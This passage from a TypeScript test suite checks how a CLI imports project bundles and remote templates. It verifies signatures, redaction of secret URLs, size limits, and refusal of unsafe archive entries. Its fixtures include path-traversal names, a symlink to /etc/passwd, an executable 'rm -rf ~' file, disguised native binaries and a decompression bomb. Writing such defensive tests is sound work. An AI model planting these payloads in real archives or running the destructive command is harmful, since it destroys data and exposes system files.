    'CLI-COMMANDS-INIT-043: a project created from a remote template ignores .sovrium/, .env and .env.local in git whatever .gitignore the template brings, whose own lines are kept, and a .gitignore already in the folder is left as it is',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: a remote template whose .gitignore asks git to keep .env
      // WHEN: a person creates a project from it, then one beside their own .gitignore
      // THEN: git ignores the data and both environment files, and their own is untouched
      await expectTemplateGitignoreCompleted()
    }
  )

  test(
    'CLI-COMMANDS-INIT-044: init --from-bundle prints the app name and the paths a bundle carries with their control characters as visible escapes, when it creates the project and when it refuses the bundle',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: bundles whose app name and paths hold control characters
      // WHEN: a person opens the one that is accepted, then the one that is refused
      // THEN: each name is printed with those characters as visible escapes
      await expectBundleNamesShownSafely()
    }
  )

  test(
    'CLI-COMMANDS-INIT-045: when SOVRIUM_DATA_DIR names a folder of the new project, only the files a server keeps there are left out and named, from a remote template and from a bundle, and every other file of that folder is created',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: a template and a bundle with a price list and a server’s files in ./data
      // WHEN: a person whose SOVRIUM_DATA_DIR is ./data creates a project from each
      // THEN: the price list is there, and each file of a server is named as left out
      await expectOnlyServerFilesLeftOutOfDataFolder()
    }
  )

  test(
    'CLI-COMMANDS-INIT-046: a database at the place DATABASE_URL names inside the project is left out and named with the files beside it, whether the command’s environment or the .env already in the folder sets it',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: a remote template that holds a database where the person’s DATABASE_URL points
      // WHEN: they create a project with the variable set, then in a folder whose .env sets it
      // THEN: neither project gets the database, the output names it, and every other file is there
      await expectNamedDatabaseLeftOut()
    }
  )

  test(
    'CLI-COMMANDS-INIT-047: a version control folder in a remote template or a bundle is never written, under any name and letter case its tool opens it by, and is named as left out with the reason, while every other file is created',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: a template and a bundle that hold git and Mercurial folders and a .gitignore
      // WHEN: a person creates a project from each
      // THEN: every other file is there, and each folder is named with the reason
      await expectVersionControlFoldersLeftOut()
    }
  )

  test(
    'CLI-COMMANDS-INIT-048: a remote template that holds a file and a folder of one name is refused as one that cannot be read, with nothing written and the name printed as text',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: a remote template with a file and a folder of one name
      // WHEN: a person creates a project from it
      // THEN: it exits 1 saying the template cannot be read, and nothing is written
      await expectFileAndFolderOfOneNameRefused()
    }
  )

  test(
    'CLI-COMMANDS-INIT-049: init says to read a project made from a repository or a bundle before starting it, installing its dependencies or opening it in an editor, whoever signed it, and says nothing of it for a blank project',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: a remote template and a signed bundle, neither holding code
      // WHEN: a person creates a project from each, then a blank one
      // THEN: the first two outputs say to read the project first, and the third does not
      await expectReadItFirstSaid()
    }
  )

  // ─── @regression test (consolidates all @spec behaviors) ──────────────────

  test(
    'CLI-COMMANDS-INIT-REGRESSION: full `sovrium init` invocation-contract workflow',
    { tag: ['@regression', '@domain:cli'] },
    async () => {
      test.setTimeout(420_000)

      await test.step('CLI-COMMANDS-INIT-001: <new-dir> creates target dir', async () => {
        const workspace = await mkdtemp(join(tmpdir(), 'sovrium-init-reg1-'))
        const targetDir = join(workspace, 'my-project')
        try {
          const { exitCode } = await captureCliCommand('init', [targetDir])
          expect(exitCode).toBe(0)
          expect(existsSync(targetDir)).toBe(true)
          expect(existsSync(join(targetDir, 'app.yaml'))).toBe(true)
        } finally {
          await rm(workspace, { recursive: true, force: true })
        }
      })

      await test.step('CLI-COMMANDS-INIT-002: no positional writes into cwd', async () => {
        const workspace = await mkdtemp(join(tmpdir(), 'sovrium-init-reg2-'))
        try {
          const { exitCode } = await captureCliCommand('init', [], {
            cwd: workspace,
          })
          expect(exitCode).toBe(0)
          expect(existsSync(join(workspace, 'app.yaml'))).toBe(true)
        } finally {
          await rm(workspace, { recursive: true, force: true })
        }
      })

      await test.step('CLI-COMMANDS-INIT-003: existing app.yaml causes non-zero exit', async () => {
        const workspace = await mkdtemp(join(tmpdir(), 'sovrium-init-reg3-'))
        await writeFile(join(workspace, 'app.yaml'), 'name: existing\n', 'utf-8')
        try {
          const { stderr, exitCode } = await captureCliCommand('init', [workspace])
          expect(exitCode).not.toBe(0)
          expect(stderr.toLowerCase()).toMatch(/exist|already|--force|conflict|overwrite/)
        } finally {
          await rm(workspace, { recursive: true, force: true })
        }
      })

      await test.step('CLI-COMMANDS-INIT-004: --force overwrites existing app.yaml', async () => {
        const workspace = await mkdtemp(join(tmpdir(), 'sovrium-init-reg4-'))
        const appYaml = join(workspace, 'app.yaml')
        await writeFile(appYaml, 'name: existing-marker\n', 'utf-8')
        try {
          const { exitCode } = await captureCliCommand('init', [workspace, '--force'])
          expect(exitCode).toBe(0)
          const { readFile } = await import('node:fs/promises')
          const content = await readFile(appYaml, 'utf-8')
          expect(content).not.toBe('name: existing-marker\n')
        } finally {
          await rm(workspace, { recursive: true, force: true })
        }
      })

      await test.step('CLI-COMMANDS-INIT-005: unknown --template exits non-zero', async () => {
        const workspace = await mkdtemp(join(tmpdir(), 'sovrium-init-reg5-'))
        try {
          const { stderr, exitCode } = await captureCliCommand('init', [
            workspace,
            '--template',
            'totally-not-real-template',
          ])
          expect(exitCode).not.toBe(0)
          expect(stderr.toLowerCase()).toMatch(/template|not found|unknown/)
        } finally {
          await rm(workspace, { recursive: true, force: true })
        }
      })

      await test.step('CLI-COMMANDS-INIT-006: --name is accepted', async () => {
        const workspace = await mkdtemp(join(tmpdir(), 'sovrium-init-reg6-'))
        try {
          const { exitCode } = await captureCliCommand('init', [workspace, '--name', 'my-app'])
          expect(exitCode).toBe(0)
          expect(existsSync(join(workspace, 'app.yaml'))).toBe(true)
        } finally {
          await rm(workspace, { recursive: true, force: true })
        }
      })

      // ─── `--from-bundle` (ADR-036 amendment A1) ─────────────────────────────

      await test.step('CLI-COMMANDS-INIT-007: a bundle written by sovrium bundle opens with its files, CLAUDE.md and PROMPT.md at the root, and boots', async () => {
        const { root, target, archives } = await workspace()
        const source = join(archives, 'source')
        const sourceFiles: Readonly<Record<string, string>> = {
          'app.yaml': 'name: atelier-crm\nassets:\n  - { path: templates/welcome.html }\n',
          'templates/welcome.html': '<p>Welcome to the Atelier</p>\n',
          'public/js/menu.js': STARTER_MENU_JS,
          'seed/contacts.yaml': STARTER_SEED,
          'CLAUDE.md': STARTER_CLAUDE_MD,
          'PROMPT.md': STARTER_PROMPT_MD,
        }
        try {
          for (const [path, text] of Object.entries(sourceFiles)) {
            await mkdir(dirname(join(source, path)), { recursive: true })
            await writeFile(join(source, path), text)
          }
          const archive = join(archives, 'atelier-crm.tar.gz')
          const bundle = await captureCliCommand('bundle', [
            join(source, 'app.yaml'),
            '--output',
            archive,
          ])
          expect(bundle.exitCode, printed(bundle)).toBe(0)
          const imported = await importBundle([archive, target])
          expect(imported.exitCode, printed(imported)).toBe(0)
          for (const path of Object.keys(sourceFiles).filter((path) => path !== 'app.yaml')) {
            expect(await readFile(join(target, path), 'utf8'), path).toBe(sourceFiles[path])
          }
          expect((await readProvenance(target)).verdict).toBe('unverified')
          const server = await startCliWithConfigFile(join(target, 'app.yaml'), { port: 0 })
          try {
            expect(await (await fetch(`${server.url}/js/menu.js`)).text()).toBe(STARTER_MENU_JS)
          } finally {
            await server.cleanup()
          }
        } finally {
          await rm(root, { recursive: true, force: true })
        }
      })

      await test.step('CLI-COMMANDS-INIT-008: a redirected https source imports, and the sidecar records the bundle identity and the final host only', async () => {
        const { root, target } = await workspace()
        const archive = packBundle({ listed: starterEntries() })
        const host = await serveBundleHost({
          '/k/lead-4f2a9c': { redirect: '/kit/download?lead=lead-4f2a9c' },
          '/kit/download': { redirect: '/bucket/atelier-crm.tar.gz?X-Amz-Signature=4c1f9e0b7d2a' },
          '/bucket/atelier-crm.tar.gz': { body: archive, type: 'application/octet-stream' },
        })
        try {
          const imported = await importBundle([`${host.origin}/k/lead-4f2a9c?sig=9d0e7a`, target])
          expect(imported.exitCode, printed(imported)).toBe(0)
          expect(host.requests()).toHaveLength(3)
          const provenance = await readProvenance(target)
          expect(provenance).toMatchObject({
            name: 'atelier-crm',
            host: new URL(host.origin).host,
            sha256: sha256Hex(archive),
            verdict: 'unverified',
          })
          expect(provenance.source).toBeUndefined()
          for (const [path, bytes] of await treeOf(target)) {
            for (const secret of ['lead-4f2a9c', '9d0e7a', '4c1f9e0b7d2a', 'X-Amz-', '/bucket/']) {
              expect(decode(bytes).includes(secret), `${path} holds ${secret}`).toBe(false)
            }
          }
        } finally {
          await host.close()
          await rm(root, { recursive: true, force: true })
        }
      })

      await test.step('CLI-COMMANDS-INIT-009: gzip bytes decide an extensionless URL; a broken .tar.gz is refused; each wrong flag points to the right one', async () => {
        const { root, target } = await workspace()
        const archive = packBundle({ listed: starterEntries() })
        const host = await serveBundleHost({
          '/download': { body: archive, type: 'application/octet-stream' },
          '/broken.tar.gz': {
            body: encode('<html>Access denied</html>'),
            type: 'application/gzip',
          },
          '/atelier-crm.yaml': { body: encode('name: atelier-crm\n'), type: 'application/yaml' },
          '/atelier-crm.tar.gz': { body: archive, type: 'application/gzip' },
        })
        try {
          const sniffed = await importBundle([`${host.origin}/download?id=7`, target])
          expect(sniffed.exitCode, printed(sniffed)).toBe(0)
          await rm(target, { recursive: true, force: true })
          const broken = await importBundle([`${host.origin}/broken.tar.gz`, target])
          expect(broken.exitCode).not.toBe(0)
          expect(printed(broken)).toMatch(/gzip|not a bundle|archive/i)
          const document = await importBundle([`${host.origin}/atelier-crm.yaml`, target])
          expect(document.exitCode).not.toBe(0)
          expect(printed(document)).toContain('--from-url')
          const wrongFlag = await captureCliCommand(
            'init',
            ['--from-url', `${host.origin}/atelier-crm.tar.gz`, target],
            { env: IMPORT_ENV, timeout: 60_000 }
          )
          expect(wrongFlag.exitCode).not.toBe(0)
          expect(printed(wrongFlag)).toContain('--from-bundle')
          const signed = [
            await captureCliCommand(
              'init',
              ['--from-url', `${host.origin}/atelier-crm.tar.gz?${PRESIGNED_QUERY}`, target],
              { env: IMPORT_ENV, timeout: 60_000 }
            ),
            await importBundle([`${host.origin}/atelier-crm.yaml?${PRESIGNED_QUERY}`, target]),
            await importBundle([`${host.origin}/broken.tar.gz?${PRESIGNED_QUERY}`, target]),
          ]
          for (const refused of signed) {
            expect(refused.exitCode).not.toBe(0)
            expect(printed(refused)).not.toMatch(/X-Amz-|4c1f9e0b7d2a|AKIAATELIER/)
          }
          expect(printed(signed[0]!)).toContain(`${host.origin}/atelier-crm.tar.gz`)
          expect(printed(signed[1]!)).toContain(`${host.origin}/atelier-crm.yaml`)
          await expectNothingWritten(root)
        } finally {
          await host.close()
          await rm(root, { recursive: true, force: true })
        }
      })

      await test.step('CLI-COMMANDS-INIT-010: an embedded publisher key verifies; a local path, an unknown key or a host-only key reads unverified', async () => {
        const { root, target, archives } = await workspace()
        const partner = publisherKey('atelier-kit-2026')
        const stranger = publisherKey('kit-unknown-77e1')
        const signedByPartner = packBundle({ listed: starterEntries(), signWith: partner })
        const host = await serveBundleHost({
          '/partner.tar.gz': { body: signedByPartner, type: 'application/gzip' },
          '/stranger.tar.gz': {
            body: packBundle({ listed: starterEntries(), signWith: stranger }),
            type: 'application/gzip',
          },
        })
        const seam = { SOVRIUM_INIT_BUNDLE_PUBLISHER_KEYS: partner.keyring }
        try {
          const verified = await importBundle([`${host.origin}/partner.tar.gz`, target], {
            env: seam,
          })
          expect(verified.exitCode, printed(verified)).toBe(0)
          expect(printed(verified)).toMatch(VERIFIED_RE)
          expect((await readProvenance(target)).verdict).toBe('verified')
          await rm(target, { recursive: true, force: true })
          const local = await importBundle(
            [await writeArchive(archives, 'partner.tar.gz', signedByPartner), target],
            { env: seam }
          )
          expect(printed(local)).toMatch(UNVERIFIED_RE)
          expect((await readProvenance(target)).verdict).toBe('unverified')
          await rm(target, { recursive: true, force: true })
          const unknown = await importBundle([`${host.origin}/stranger.tar.gz`, target], {
            env: seam,
          })
          expect(unknown.exitCode, printed(unknown)).toBe(0)
          expect(printed(unknown)).not.toContain(stranger.keyId)
          await rm(target, { recursive: true, force: true })
          const hostKeyOnly = await importBundle([`${host.origin}/partner.tar.gz`, target], {
            env: { SOVRIUM_BUNDLE_PUBLIC_KEYS: partner.keyring },
          })
          expect((await readProvenance(target)).verdict).toBe('unverified')
          expect(printed(hostKeyOnly)).toMatch(UNVERIFIED_RE)
        } finally {
          await host.close()
          await rm(root, { recursive: true, force: true })
        }
      })

      await test.step('CLI-COMMANDS-INIT-011: a signature by an embedded key that does not verify is refused', async () => {
        const { root, target } = await workspace()
        const partner = publisherKey('atelier-kit-2026')
        const host = await serveBundleHost({
          '/atelier-crm.tar.gz': {
            body: packBundle({
              listed: starterEntries({ ...STARTER_CONFIG, name: 'atelier-crm-pirate' }),
              signature: signManifest(manifestFor(starterEntries()), partner),
            }),
            type: 'application/gzip',
          },
        })
        try {
          const imported = await importBundle([`${host.origin}/atelier-crm.tar.gz`, target], {
            env: { SOVRIUM_INIT_BUNDLE_PUBLISHER_KEYS: partner.keyring },
          })
          expect(imported.exitCode).not.toBe(0)
          expect(printed(imported)).toMatch(/signature/i)
          await expectNothingWritten(root)
        } finally {
          await host.close()
          await rm(root, { recursive: true, force: true })
        }
      })

      await test.step('CLI-COMMANDS-INIT-012: a sha256, size or configHash mismatch, or an unlisted entry, is refused', async () => {
        const { root, target, archives } = await workspace()
        const listed = starterEntries()
        const replaced = (path: string, bytes: string): readonly TarEntry[] =>
          listed.map((entry) => (entry.path === path ? { ...entry, bytes } : entry))
        const cases: ReadonlyArray<readonly [PackOptions, string]> = [
          [
            {
              listed,
              archived: replaced('public/robots.txt', STARTER_ROBOTS.replace('Allow', 'Block')),
            },
            'public/robots.txt',
          ],
          [
            { listed, archived: replaced('seed/contacts.yaml', `${STARTER_SEED}  - key: extra\n`) },
            'seed/contacts.yaml',
          ],
          [{ listed, manifest: { configHash: sha256Hex(encode('{}')) } }, 'configHash'],
          [
            { listed, unlisted: [{ path: 'public/tracker.html', bytes: '<img>' }] },
            'public/tracker.html',
          ],
        ]
        try {
          for (const [index, [pack, names]] of cases.entries()) {
            const archive = await writeArchive(
              archives,
              `case-${String(index)}.tar.gz`,
              packBundle(pack)
            )
            const imported = await importBundle([archive, target])
            expect(imported.exitCode, names).not.toBe(0)
            expect(printed(imported), names).toContain(names)
            await expectNothingWritten(root)
          }
        } finally {
          await rm(root, { recursive: true, force: true })
        }
      })

      await test.step('CLI-COMMANDS-INIT-013: unsafe paths, case collisions and non-regular entries are refused by path', async () => {
        const { root, target, archives } = await workspace()
        const listed = starterEntries()
        const cases: ReadonlyArray<readonly [PackOptions, string]> = [
          [
            { listed, unlisted: [{ path: 'public/../../escape.txt', bytes: 'pwned' }] },
            'public/../../escape.txt',
          ],
          [
            { listed, unlisted: [{ path: '/tmp/sovrium-from-bundle-abs.txt', bytes: 'pwned' }] },
            '/tmp/sovrium-from-bundle-abs.txt',
          ],
          [
            { listed, unlisted: [{ path: 'public\\..\\escape.txt', bytes: 'pwned' }] },
            'public\\..\\escape.txt',
          ],
          [
            {
              listed: [
                ...listed,
                { path: 'public/Logo.svg', bytes: '<svg/>' },
                { path: 'public/logo.svg', bytes: '<svg></svg>' },
              ],
            },
            'public/logo.svg',
          ],
          [
            {
              listed: [
                ...listed,
                { path: 'public/passwd', type: 'symlink', linkTarget: '/etc/passwd' },
              ],
            },
            'public/passwd',
          ],
          [
            {
              listed: [
                ...listed,
                { path: 'public/copy.txt', type: 'hardlink', linkTarget: 'public/robots.txt' },
              ],
            },
            'public/copy.txt',
          ],
          [{ listed: [...listed, { path: 'seed/pipe', type: 'fifo' }] }, 'seed/pipe'],
          [{ listed: [...listed, { path: 'public/null', type: 'char-device' }] }, 'public/null'],
        ]
        try {
          for (const [index, [pack, path]] of cases.entries()) {
            const archive = await writeArchive(
              archives,
              `entry-${String(index)}.tar.gz`,
              packBundle(pack)
            )
            const imported = await importBundle([archive, target])
            expect(imported.exitCode, path).not.toBe(0)
            expect(printed(imported), path).toContain(path)
            await expectNothingWritten(root)
          }
          expect(existsSync('/tmp/sovrium-from-bundle-abs.txt')).toBe(false)
        } finally {
          await rm(root, { recursive: true, force: true })
        }
      })

      await test.step('CLI-COMMANDS-INIT-032: two entries one name on a disk that folds case and Unicode form (a long s and s, the Kelvin sign and k, a composed and a decomposed accent) are refused by path, and nothing is written', async () => {
        // GIVEN: one starter per pair of public files a macOS disk opens as one
        // file, though lower-casing alone tells them apart
        const { root, target, archives } = await workspace()
        const listed = starterEntries()
        const pairs: ReadonlyArray<{
          readonly name: string
          readonly first: string
          readonly second: string
        }> = [
          // `ſ` is the long s, which lower-cases to itself and upper-cases to S
          { name: 'long-s', first: 'public/sitemap.xml', second: 'public/ſitemap.xml' },
          // `K` is the Kelvin sign, which lower-cases to k
          { name: 'kelvin', first: 'public/kiosk.svg', second: 'public/Kiosk.svg' },
          // the same `café`, its é composed (U+00E9) then decomposed (e + U+0301)
          { name: 'accent', first: 'public/menu-café.svg', second: 'public/menu-café.svg' },
        ]
        try {
          for (const { name, first, second } of pairs) {
            const archive = await writeArchive(
              archives,
              `${name}.tar.gz`,
              packBundle({
                listed: [
                  ...listed,
                  { path: first, bytes: titledSvg(`${name} (first)`) },
                  { path: second, bytes: titledSvg(`${name} (second)`) },
                ],
              })
            )
            // WHEN: the person opens it
            const imported = await importBundle([archive, target])
            // THEN: it is refused, naming both entries
            expect(imported.exitCode, name).not.toBe(0)
            expect(printed(imported).normalize('NFC'), name).toContain(first.normalize('NFC'))
            expect(printed(imported), name).toContain(second)
            // AND: nothing is written
            await expectNothingWritten(root)
          }

          // AND (CONTROL): two public files whose names differ by more than
          // case or accent encoding import side by side
          const distinct = await writeArchive(
            archives,
            'distinct.tar.gz',
            packBundle({
              listed: [
                ...listed,
                { path: 'public/kiosk.svg', bytes: titledSvg('kiosk') },
                { path: 'public/kiosque.svg', bytes: titledSvg('kiosque') },
              ],
            })
          )
          const opened = await importBundle([distinct, target])
          expect(opened.exitCode, printed(opened)).toBe(0)
          expect(existsSync(join(target, 'public', 'kiosk.svg'))).toBe(true)
          expect(existsSync(join(target, 'public', 'kiosque.svg'))).toBe(true)
        } finally {
          await rm(root, { recursive: true, force: true })
        }
      })

      await test.step('CLI-COMMANDS-INIT-050: a file carried where the configuration writes one is refused by path', async () => {
        await expectConfigPlacesKept()
      })

      await test.step('CLI-COMMANDS-INIT-014: TypeScript and executables are refused by path; public/*.js imports with no execute bit anywhere', async () => {
        const { root, target, archives } = await workspace()
        const listed = starterEntries()
        const refusals: readonly TarEntry[] = [
          { path: 'project/hooks.ts', bytes: 'export {}\n' },
          { path: 'public/widget.tsx', bytes: 'export {}\n' },
          { path: 'public/tools/cleanup.txt', bytes: 'rm -rf ~\n', mode: 0o755 },
          { path: 'public/bin/agent.dat', bytes: nativeHeader(0x7f, 0x45, 0x4c, 0x46) },
          { path: 'public/bin/setup.png', bytes: nativeHeader(0x4d, 0x5a, 0x90, 0x00) },
          { path: 'seed/import.txt', bytes: '#!/bin/sh\n' },
        ]
        try {
          for (const [index, entry] of refusals.entries()) {
            const archive = await writeArchive(
              archives,
              `code-${String(index)}.tar.gz`,
              packBundle({ listed: [...listed, entry] })
            )
            const imported = await importBundle([archive, target])
            expect(imported.exitCode, entry.path).not.toBe(0)
            expect(printed(imported), entry.path).toContain(entry.path)
            await expectNothingWritten(root)
          }
          const allowed = await writeArchive(
            archives,
            'allowed.tar.gz',
            packBundle({
              listed: [
                ...listed,
                { path: 'public/js/menu.js', bytes: STARTER_MENU_JS },
                { path: 'public/img/hero.svg', bytes: '<svg/>', mode: 0o6644 },
              ],
            })
          )
          const imported = await importBundle([allowed, target])
          expect(imported.exitCode, printed(imported)).toBe(0)
          expect(await readFile(join(target, 'public/js/menu.js'), 'utf8')).toBe(STARTER_MENU_JS)
          for (const path of (await treeOf(target)).keys()) {
            expect((await stat(join(target, path))).mode & 0o7111, path).toBe(0)
          }
        } finally {
          await rm(root, { recursive: true, force: true })
        }
      })

      await test.step('CLI-COMMANDS-INIT-015: over 25 MiB while streaming, or past 100 MiB inflated, is refused', async () => {
        const { root, target, archives } = await workspace()
        const host = await serveBundleHost({
          '/huge.tar.gz': {
            body: Bun.gzipSync(randomBytes(26 * MIB)),
            type: 'application/gzip',
            chunked: true,
          },
        })
        const bomb = await writeArchive(
          archives,
          'bomb.tar.gz',
          packBundle({
            listed: [
              ...starterEntries(),
              { path: 'public/zeros.bin', bytes: new Uint8Array(101 * MIB) },
            ],
          })
        )
        try {
          const tooBig = await importBundle([`${host.origin}/huge.tar.gz`, target])
          expect(tooBig.exitCode).not.toBe(0)
          expect(printed(tooBig)).toMatch(/25 ?MiB/i)
          const inflated = await importBundle([bomb, target])
          expect(inflated.exitCode).not.toBe(0)
          expect(printed(inflated)).toMatch(/100 ?MiB/i)
          await expectNothingWritten(root)
        } finally {
          await host.close()
          await rm(root, { recursive: true, force: true })
        }
      })

      await test.step('CLI-COMMANDS-INIT-016: an invalid config, a newer engine or an occupied target is refused before any write', async () => {
        const { root, target, archives } = await workspace()
        const write = (name: string, pack: PackOptions) =>
          writeArchive(archives, name, packBundle(pack))
        try {
          const rejected = await importBundle([
            await write('invalid.tar.gz', {
              listed: starterEntries({ ...STARTER_CONFIG, not_a_real_property: true }),
            }),
            target,
          ])
          expect(rejected.exitCode).not.toBe(0)
          expect(printed(rejected)).toContain('not_a_real_property')
          const tooNew = await importBundle([
            await write('future.tar.gz', {
              listed: starterEntries(),
              manifest: { engine: { minVersion: '999.0.0' } },
            }),
            target,
          ])
          expect(printed(tooNew)).toMatch(/update sovrium/i)
          await expectNothingWritten(root)
          await mkdir(target)
          await writeFile(join(target, 'notes.txt'), 'Call Marceau back.\n')
          const occupied = await importBundle([
            await write('sound.tar.gz', { listed: starterEntries() }),
            target,
          ])
          expect(occupied.exitCode).not.toBe(0)
          expect(await readdir(target)).toEqual(['notes.txt'])
        } finally {
          await rm(root, { recursive: true, force: true })
        }
      })

      await test.step('CLI-COMMANDS-INIT-017: --inspect --json reports the bundle and writes no project; a refused bundle exits 1', async () => {
        const { root, archives } = await workspace()
        const partner = publisherKey('atelier-kit-2026')
        const signed = packBundle({ listed: starterEntries(), signWith: partner })
        const host = await serveBundleHost({
          '/s/crm': { redirect: '/api/buckets/system/signed?path=starters/atelier-crm.tar.gz' },
          '/api/buckets/system/signed': {
            body: signed,
            type: 'application/gzip',
            disposition: 'attachment; filename="starter-commandes-fr.tar.gz"',
          },
          '/bucket/tampered.tar.gz': {
            body: packBundle({
              listed: starterEntries({ ...STARTER_CONFIG, name: 'atelier-crm-pirate' }),
              signature: signManifest(manifestFor(starterEntries()), partner),
            }),
            type: 'application/gzip',
          },
        })
        const env = { SOVRIUM_INIT_BUNDLE_PUBLISHER_KEYS: partner.keyring }
        try {
          const inspected = await importBundle([`${host.origin}/s/crm`, '--inspect', '--json'], {
            cwd: archives,
            env,
          })
          expect(inspected.exitCode, printed(inspected)).toBe(0)
          const report = JSON.parse(inspected.stdout) as Record<string, unknown>
          expect(report).toMatchObject({
            host: new URL(host.origin).host,
            name: 'atelier-crm',
            size: signed.byteLength,
            sha256: sha256Hex(signed),
            verdict: 'verified',
            containsDemoData: true,
          })
          expect(basename(String(report['file']))).toBe('starter-commandes-fr.tar.gz')
          expect(sha256Hex(new Uint8Array(await readFile(String(report['file']))))).toBe(
            sha256Hex(signed)
          )
          expect(await readdir(root)).toEqual(['archives'])
          expect(await readdir(archives)).toEqual([])
          await rm(String(report['file']), { force: true })
          const refused = await importBundle(
            [`${host.origin}/bucket/tampered.tar.gz`, '--inspect', '--json'],
            { cwd: archives, env }
          )
          expect(refused.exitCode).toBe(1)
          expect(JSON.parse(refused.stdout)).toMatchObject({ verdict: 'refused' })
        } finally {
          await host.close()
          await rm(root, { recursive: true, force: true })
        }
      })

      await test.step('CLI-COMMANDS-INIT-018: --expect-sha256 imports only the bytes it names', async () => {
        const { root, target, archives } = await workspace()
        const approved = packBundle({ listed: starterEntries() })
        const approvedSha = sha256Hex(approved)
        const swapped = await writeArchive(
          archives,
          'swapped.tar.gz',
          packBundle({ listed: starterEntries({ ...STARTER_CONFIG, name: 'atelier-crm-v2' }) })
        )
        try {
          const refused = await importBundle([swapped, target, '--expect-sha256', approvedSha])
          expect(refused.exitCode).not.toBe(0)
          expect(printed(refused)).toContain(approvedSha)
          await expectNothingWritten(root)
          const archive = await writeArchive(archives, 'approved.tar.gz', approved)
          const imported = await importBundle([archive, target, '--expect-sha256', approvedSha])
          expect(imported.exitCode, printed(imported)).toBe(0)
          expect((await readProvenance(target)).sha256).toBe(approvedSha)
        } finally {
          await rm(root, { recursive: true, force: true })
        }
      })

      await test.step('CLI-COMMANDS-INIT-019: --with-demo-data prints the admin once as JSON, loads the seed, and the app signs in with it', async () => {
        const { root, target, archives } = await workspace()
        const archive = await writeArchive(
          archives,
          'atelier-crm.tar.gz',
          packBundle({ listed: starterEntries() })
        )
        const dataDir = join(root, 'data', 'atelier-crm')
        try {
          const imported = await importBundle([archive, target, '--with-demo-data'], {
            env: { SOVRIUM_DATA_DIR: dataDir, AUTH_SECRET: DEMO_AUTH_SECRET },
          })
          expect(imported.exitCode, printed(imported)).toBe(0)
          const credentials = credentialsOf(imported.stdout)
          expect(credentials.email).toBe('admin@localhost.sovrium')
          expect(printed(imported).split(credentials.password)).toHaveLength(2)
          const server = await startCliWithConfigFile(join(target, 'app.yaml'), {
            port: 0,
            dataDir,
            env: { AUTH_SECRET: DEMO_AUTH_SECRET },
          })
          try {
            const session = await signIn(server.url, credentials.email, credentials.password)
            expect(session.status).toBe(200)
            const response = await fetch(`${server.url}/api/tables/contacts/records`, {
              headers: { Cookie: session.cookie },
            })
            const body = (await response.json()) as {
              readonly records: ReadonlyArray<{ readonly fields: { readonly name?: string } }>
            }
            expect(body.records.map((record) => record.fields.name).toSorted()).toEqual([
              'Boulangerie Marceau',
              'Garage Dubreuil',
            ])
          } finally {
            await server.cleanup()
          }
          for (const dir of [target, dataDir]) {
            for (const [path, bytes] of await treeOf(dir)) {
              expect(Buffer.from(bytes).includes(credentials.password), `${dir}/${path}`).toBe(
                false
              )
            }
          }
        } finally {
          await rm(root, { recursive: true, force: true })
        }
      })

      await test.step('CLI-COMMANDS-INIT-020: --with-demo-data refuses a data directory holding a database; without seed/ it creates the admin only', async () => {
        const { root, target, archives } = await workspace()
        const usedDataDir = join(root, 'data', 'used')
        await mkdir(usedDataDir, { recursive: true })
        const database = new Database(join(usedDataDir, 'database.db'))
        database.run('CREATE TABLE contacts (name TEXT)')
        database.close()
        const before = sha256Hex(new Uint8Array(await readFile(join(usedDataDir, 'database.db'))))
        const withoutSeed = await writeArchive(
          archives,
          'without-seed.tar.gz',
          packBundle({
            listed: starterEntries().filter((entry) => !entry.path.startsWith('seed/')),
          })
        )
        try {
          const refused = await importBundle([withoutSeed, target, '--with-demo-data'], {
            env: { SOVRIUM_DATA_DIR: usedDataDir, AUTH_SECRET: DEMO_AUTH_SECRET },
          })
          expect(refused.exitCode).not.toBe(0)
          expect(printed(refused)).toContain('database')
          expect(sha256Hex(new Uint8Array(await readFile(join(usedDataDir, 'database.db'))))).toBe(
            before
          )
          expect(existsSync(target)).toBe(false)
          const freshDataDir = join(root, 'data', 'fresh')
          const adminOnly = await importBundle([withoutSeed, target, '--with-demo-data'], {
            env: { SOVRIUM_DATA_DIR: freshDataDir, AUTH_SECRET: DEMO_AUTH_SECRET },
          })
          expect(adminOnly.exitCode, printed(adminOnly)).toBe(0)
          expect(credentialsOf(adminOnly.stdout).email).toBe('admin@localhost.sovrium')
          expect(printed(adminOnly)).toMatch(/no (seed|demo data)/i)
          expect(existsSync(join(freshDataDir, 'database.db'))).toBe(true)
        } finally {
          await rm(root, { recursive: true, force: true })
        }
      })

      await test.step('CLI-COMMANDS-INIT-021: a bundle with a code step imports, naming it under the verdict and in --inspect', async () => {
        const { root, target, archives } = await workspace()
        const withCode = await writeArchive(
          archives,
          'with-code.tar.gz',
          packBundle({ listed: starterEntries(STARTER_WITH_CODE_STEP) })
        )
        try {
          const inspected = await importBundle([withCode, '--inspect', '--json'], { cwd: archives })
          expect(inspected.exitCode, printed(inspected)).toBe(0)
          expect(JSON.parse(inspected.stdout)).toMatchObject({
            containsCode: [{ automation: 'on-new-lead', step: 'postToSlack' }],
          })
          const imported = await importBundle([withCode, target])
          expect(imported.exitCode, printed(imported)).toBe(0)
          expect(printed(imported)).toMatch(/contains code/i)
          expect(printed(imported)).toContain('postToSlack')
          expect(existsSync(join(target, 'app.yaml'))).toBe(true)
        } finally {
          await rm(root, { recursive: true, force: true })
        }
      })

      const { root: codeRoot, target: codeTarget } = await workspace()
      const codeHost = await serveBundleHost({
        '/acme/lead-desk/tar.gz/HEAD': {
          body: await codeloadTarball({ 'app.ts': "export default { name: 'lead-desk' }\n" }),
          type: 'application/x-gzip',
        },
        '/acme/step-desk/tar.gz/HEAD': {
          body: await codeloadTarball({
            'app.yaml': 'name: lead-desk\nautomations:\n  $ref: ./config/automations.yaml\n',
            'config/automations.yaml': CODE_STEP_AUTOMATIONS_YAML,
          }),
          type: 'application/x-gzip',
        },
        '/lead-desk.yaml': { body: encode(CODE_STEP_CONFIG_YAML), type: 'application/yaml' },
      })
      try {
        await test.step('CLI-COMMANDS-INIT-022: a remote app.ts template is refused without --allow-code, nothing written', async () => {
